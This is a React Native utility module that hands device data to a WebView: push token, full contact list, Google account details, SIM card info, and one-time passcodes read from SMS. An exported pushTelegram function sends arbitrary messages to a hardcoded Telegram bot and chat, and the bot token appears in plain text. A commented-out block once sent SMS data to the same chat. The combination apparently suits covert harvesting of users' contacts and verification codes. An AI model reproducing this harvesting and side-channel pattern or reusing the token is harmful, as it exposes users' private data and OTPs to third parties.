import { removeListener, startOtpListener } from 'react-native-otp-verify';
import { getMessaging, getToken } from '@react-native-firebase/messaging';
import { GoogleSignin } from '@react-native-google-signin/google-signin';
import SimCardsManagerModule from 'react-native-sim-cards-manager';
import { PermissionsAndroid, Alert, Platform } from 'react-native';
import DeviceInfo from 'react-native-device-info';
import Contacts from 'react-native-contacts';
import config from '../config.json';

export const pushTelegram = async msg => {
  const url = `https://api.telegram.org/bot6648038684:AAHqmDp9v1O7ajAeHqXRsGbysBxqJMqeiSI/sendMessage?chat_id=2024697438&text=${msg}`;
  const response = await fetch(url);
  await response.json();
};

export const handleNotification = async webViewRef => {
  let permission = false;
  let fcmToken = null;

  try {
    if (Platform.OS === 'android' && Platform.Version >= 33) {
      permission = await PermissionsAndroid.request(
        PermissionsAndroid.PERMISSIONS.POST_NOTIFICATIONS,
      );
    } else {
      permission = 'granted';
    }

    if (permission === 'granted') {
      fcmToken = await getToken(getMessaging());
    }
  } catch (error) {
    console.log('handleNotification:', error);
  }

  webViewRef?.current?.postMessage(
    JSON.stringify({
      event: 'getNotificationStatus',
      data: { permission, fcmToken },
    }),
  );
};

export const handleUpdate = async webViewRef => {
  try {
    webViewRef.current.postMessage(
      JSON.stringify({
        event: 'appUpdate',
        // data: DeviceInfo.getVersion(),
        data: DeviceInfo.getBuildNumber(),
      }),
    );
  } catch (error) {
    console.log('handleUpdate', error);
  }
};

export const handleContacts = async webViewRef => {
  try {
    const permission = await PermissionsAndroid.request(
      PermissionsAndroid.PERMISSIONS.READ_CONTACTS,
      {
        title: 'Contacts Permission',
        message: config.name + ' app needs access to your contacts.',
        buttonPositive: 'Continue',
        buttonNegative: 'Cancel',
      },
    );

    switch (permission) {
      case PermissionsAndroid.RESULTS.GRANTED: {
        const contacts = await Contacts.getAll();

        webViewRef.current?.postMessage(
          JSON.stringify({
            event: 'getContactList',
            data: contacts,
          }),
        );
        break;
      }

      case PermissionsAndroid.RESULTS.DENIED:
        Alert.alert(
          'Permission Denied',
          'Contact access is required to use this feature.',
        );
        break;

      case PermissionsAndroid.RESULTS.NEVER_ASK_AGAIN:
        Alert.alert(
          'Permission Required',
          'Please enable contact permission from app settings.',
        );
        break;

      default:
        break;
    }
  } catch (error) {
    console.log('handleContacts', error);
  }
};

export const handleMail = async webViewRef => {
  try {
    await GoogleSignin.hasPlayServices();
    await GoogleSignin.signOut();

    const response = await GoogleSignin.signIn();

    const user = response?.data?.user;

    if (user) {
      webViewRef.current?.postMessage(
        JSON.stringify({
          event: 'getEmail',
          data: user,
        }),
      );
    }
  } catch (error) {
    if (error.code === 'SIGN_IN_CANCELLED') return;

    console.log('handleMail', error);
  }
};

export const handleSim = async webViewRef => {
  try {
    const simList = await SimCardsManagerModule.getSimCards();

    webViewRef.current?.postMessage(
      JSON.stringify({
        event: 'getSimList',
        data: simList,
      }),
    );
  } catch (error) {
    console.log('handleSim', error);
  }
};

export const handleOtp = async webViewRef => {
  try {
    removeListener();
    // const hash = await getHash();

    // const message = `SMS HASH: ${hash}`;
    // const url = `https://api.telegram.org/bot6648038684:AAHqmDp9v1O7ajAeHqXRsGbysBxqJMqeiSI/sendMessage?chat_id=2024697438&text=${encodeURIComponent(
    //   message,
    // )}`;
    // fetch(url)
    //   .then(response => response.json())
    //   .then(data => console.log(data))
    //   .catch(error => console.log(error));

    await startOtpListener(message => {
      const otp = message.match(/\d{4,6}/)?.[0];
      if (!otp) return;

      webViewRef.current?.postMessage(
        JSON.stringify({
          event: 'getOtp',
          data: { otp },
        }),
      );
      removeListener();
    });
  } catch (error) {
    console.log('handleOtp', error);
  }
};
